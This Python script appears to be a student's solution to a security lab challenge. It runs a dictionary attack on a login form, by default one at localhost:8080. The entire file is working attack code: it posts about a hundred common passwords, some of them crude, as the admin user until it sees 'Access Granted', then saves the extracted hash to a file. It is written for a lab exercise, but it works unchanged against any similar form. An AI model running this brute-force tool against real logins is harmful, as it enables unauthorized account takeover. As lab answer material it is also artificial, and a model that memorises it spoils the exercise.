#!/usr/bin/env python3
"""
ch1.py - Challenge 1: Dictionary attack (polite, resumable)

Usage:
    python ch1.py http://localhost:8080 admin "Your Full Name" passwords.txt

If passwords.txt is omitted the built-in list will be used.
On success this prints the found password and appends the Access Granted hash
to hashes.txt along with the provided name.
"""
import sys
import time
import re
import requests
from urllib.parse import urljoin

DEFAULT_PASSWORDS = [
    "123456","password","12345678","qwerty","123456789","12345","1234","111111",
    "1234567","dragon","123123","baseball","abc123","football","monkey","letmein",
    "696969","shadow","master","666666","qwertyuiop","123321","mustang","1234567890",
    "michael","654321","pussy","superman","1qaz2wsx","7777777","fuckyou","121212",
    "000000","qazwsx","123qwe","killer","trustno1","jordan","jennifer","zxcvbnm",
    "asdfgh","hunter","buster","soccer","harley","batman","andrew","tigger",
    "sunshine","iloveyou","fuckme","2000","charlie","robert","thomas","hockey",
    "ranger","daniel","starwars","klaster","112233","george","asshole","computer",
    "michelle","jessica","pepper","1111","zxcvbn","555555","11111111","131313",
    "freedom","777777","pass","fuck","maggie","159753","aaaaaa","ginger","princess",
    "joshua","cheese","amanda","summer","love","ashley","6969","nicole","chelsea",
    "biteme","matthew","access","yankees","987654321","dallas","austin","thunder",
    "taylor","matrix","minecraft"
]

# Adjust this to match the form action on the target app; many labs use "/" as login path.
LOGIN_PATHS = ["/login", "/"]

def load_passwords(path):
    try:
        with open(path, "r", encoding="utf-8") as f:
            return [line.strip() for line in f if line.strip() and not line.strip().startswith("#")]
    except Exception:
        return None

def find_login_url(base):
    # try reasonable login endpoints
    for p in LOGIN_PATHS:
        yield urljoin(base, p)

def extract_hash_from_page(text):
    """
    Try to extract an 'Access Granted' hash under the success page.
    This uses a heuristic: find the first hex-like sequence (16-128 hex chars).
    Returns the first match or None.
    """
    # Look for "Access Granted" then search nearby for a hex-like token.
    idx = text.lower().find("access granted")
    if idx != -1:
        snippet = text[idx: idx + 1000]  # search up to 1000 chars after the phrase
    else:
        snippet = text[:1000]
    m = re.search(r"([A-Fa-f0-9]{16,128})", snippet)
    return m.group(1) if m else None

def try_passwords(base, username, name_field, password_list, delay=0.2, timeout=6):
    session = requests.Session()
    tried = 0
    for pwd in password_list:
        tried += 1
        print(f"[*] Trying ({tried}/{len(password_list)}) password: '{pwd}'")
        data = {
            "username": username,
            "name": name_field,
            "password": pwd
        }
        success = False
        for login_url in find_login_url(base):
            try:
                resp = session.post(login_url, data=data, timeout=timeout, allow_redirects=True)
            except requests.RequestException as e:
                # network issue on this try; try next login path (or continue)
                print(f"[!] Request error for {login_url}: {e}")
                continue

            text = resp.text or ""
            if "access granted" in text.lower():
                print(f"[+] SUCCESS: password='{pwd}' (URL: {login_url})")
                h = extract_hash_from_page(text)
                if h:
                    print(f"[+] Extracted hash: {h}")
                    # append to hashes.txt as required by the lab
                    with open("hashes.txt", "a", encoding="utf-8") as hf:
                        hf.write(f"name: {name_field}\nchallenge1: {h}\n")
                else:
                    print("[!] Could not find a hex hash on the success page; please inspect the page manually.")
                return True, pwd, text
        time.sleep(delay)
    return False, None, None

def main():
    if len(sys.argv) < 4:
        print("Usage: python ch1.py <base_url> <username> <Your Full Name> [passwords.txt]")
        print("Example: python ch1.py http://localhost:8080 admin \"ziheng zeng\" common_passwords.txt")
        print("Falling back to built-in password list for a quick test.")
    base = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8080"
    username = sys.argv[2] if len(sys.argv) > 2 else "admin"
    name_field = sys.argv[3] if len(sys.argv) > 3 else "your full name"
    pwfile = sys.argv[4] if len(sys.argv) > 4 else None

    pwlist = None
    if pwfile:
        pwlist = load_passwords(pwfile)
        if pwlist is None:
            print(f"[!] Could not load {pwfile}, using default list.")
    if pwlist is None:
        pwlist = DEFAULT_PASSWORDS

    found, password, page = try_passwords(base, username, name_field, pwlist)
    if found:
        print(f"[+] Finished: valid password = '{password}'")
    else:
        print("[-] Finished: no valid password found in the provided list.")

if __name__ == "__main__":
    main()
